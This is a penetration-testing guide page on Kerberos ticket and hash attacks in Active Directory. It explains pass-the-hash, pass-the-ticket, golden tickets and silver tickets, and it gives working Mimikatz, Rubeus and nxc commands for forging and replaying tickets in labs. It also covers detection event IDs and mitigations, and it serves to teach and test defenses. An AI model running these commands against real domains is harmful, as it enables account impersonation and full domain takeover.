[Home](../README.md) / [Active Directory](README.md) / Active Directory: Kerberos

# Ticket and hash attacks

| Reference | Details |
|---|---|
| **Summary** | Use of stolen hashes and tickets, and forged golden and silver tickets. |
| **Impact** | Access as another user without a password, up to full domain control. |
| **Typical severity** | Critical |
| **CWE** | [CWE-287](https://cwe.mitre.org/data/definitions/287.html), [CWE-294](https://cwe.mitre.org/data/definitions/294.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | Mimikatz, Rubeus, Impacket |
| **Remediation** | Protect administrator credentials, use Protected Users and reset `krbtgt` after a compromise. |
| **Practice** | 4 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Services for a silver ticket](#services-for-a-silver-ticket) · [Tests](#tests) · [Detection](#detection) · [Mitigation](#mitigation)

## What it is

| Attack | What is needed | What it gives |
|---|---|---|
| Pass-the-hash | NT hash of a user | NTLM login as this user |
| Pass-the-ticket | Ticket from the memory of a host | Kerberos access as this user until the ticket ends |
| Golden ticket | Key of `krbtgt` | A TGT for any user in the domain |
| Silver ticket | Key of a service or computer account | A ticket for one service on one host |

## Why it works

**Pass-the-hash:** NTLM calculates its answer from the hash, not from the password. The hash is therefore as good as the password.

**Pass-the-ticket:** a ticket is valid for whoever presents it with its session key. It is not bound to a computer.

**Golden ticket:** the KDC trusts every TGT that is protected with the `krbtgt` key. Whoever has this key can write a TGT with any name and groups. It stays usable until the key is changed.

**Silver ticket:** a service trusts every ticket that is protected with its own key. The domain controller is not asked, so its logs show no request.

## Services for a silver ticket

| SPN type | Gives access to |
|---|---|
| `cifs` | File shares |
| `HOST` | Scheduled tasks and services |
| `HTTP` | Web and WinRM services |
| `MSSQLSvc` | SQL Server |
| `LDAP` | Directory queries |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Use a hash to confirm reuse</b></summary>

**Goal:** Show that a hash gives access without its password.

**Method:** Run one harmless command on an agreed host.

**Steps**

1. From Linux:

```bash
nxc smb HOST_IP -u USER -H NT_HASH -x whoami
```

2. From an elevated terminal on Windows, open a window that uses the hash:

```
sekurlsa::pth /user:USER /domain:example.local /ntlm:NT_HASH /run:powershell.exe
```

3. In the new window, run `dir \\HOST01\c$`. The command `whoami` still shows your own name, because the hash is used only on the network.

</details>

<details>
<summary><b>Test 2: Load a ticket</b></summary>

**Goal:** Show that a copied ticket gives access.

**Method:** Load the ticket of a test account in another session.

**Steps**

1. Load it:

```cmd
Rubeus.exe ptt /ticket:ticket.kirbi
```

2. Check it and open the share of an agreed host by name:

```cmd
klist
dir \\HOST01.example.local\c$
```

3. Delete the ticket:

```cmd
klist purge
```

</details>

<details>
<summary><b>Test 3: Create a golden ticket in a lab</b></summary>

**Goal:** Understand the impact of a stolen `krbtgt` key.

**Method:** Create a ticket for a test user and check access to the domain controller.

**Steps**

1. Use a lab. A client report normally needs only proof that the key could be read, as in [DCSync](18-dcsync.md).
2. Find the domain SID with `Get-DomainSID`.
3. Create the ticket and load it:

```
kerberos::golden /user:testuser /domain:example.local /sid:DOMAIN_SID /krbtgt:KRBTGT_HASH /ptt
```

4. Check with `dir \\DC01.example.local\c$`, then run `klist purge`.

| Option | Meaning |
|---|---|
| `/sid` | SID of the domain, without the last user number |
| `/krbtgt` | NT hash of `krbtgt`. `/aes256` uses the AES key |
| `/id` | User number (RID). The default is 500 |
| `/ptt` | Load the ticket directly |

</details>

<details>
<summary><b>Test 4: Create a silver ticket in a lab</b></summary>

**Goal:** Show that a service key is enough for access to that service.

**Method:** Create a `cifs` ticket with the key of the computer account.

**Steps**

1. Create it:

```
kerberos::golden /user:testuser /domain:example.local /sid:DOMAIN_SID /target:HOST01.example.local /service:cifs /rc4:COMPUTER_HASH /ptt
```

2. Open `\\HOST01.example.local\c$`. Other services on the host are still closed.
3. Delete the ticket with `klist purge`.

Updated domain controllers and hosts check tickets more strictly, for example whether the user name exists. An old example can therefore fail.

</details>

## Detection

| Sign | Meaning |
|---|---|
| 4624 with logon type 9 | Possible pass-the-hash with `sekurlsa::pth` |
| 4769 without an earlier 4768 | A TGT that the KDC did not create |
| Ticket with a very long lifetime | Default of some tools |
| RC4 tickets in an AES domain | Possible forged ticket |

## Mitigation

- Keep Domain Admins away from normal hosts, so their secrets are not in memory there.
- Use Windows LAPS, Credential Guard and Protected Users.
- After a compromise, reset `krbtgt` **twice**. The domain accepts the present and the previous key. Wait for replication and at least the lifetime of a ticket between both resets.
- Use managed service accounts, whose passwords change automatically.

---

Previous: [AS-REP roasting](14-as-rep-roasting.md) | Next: [Kerberos delegation](16-kerberos-delegation.md)
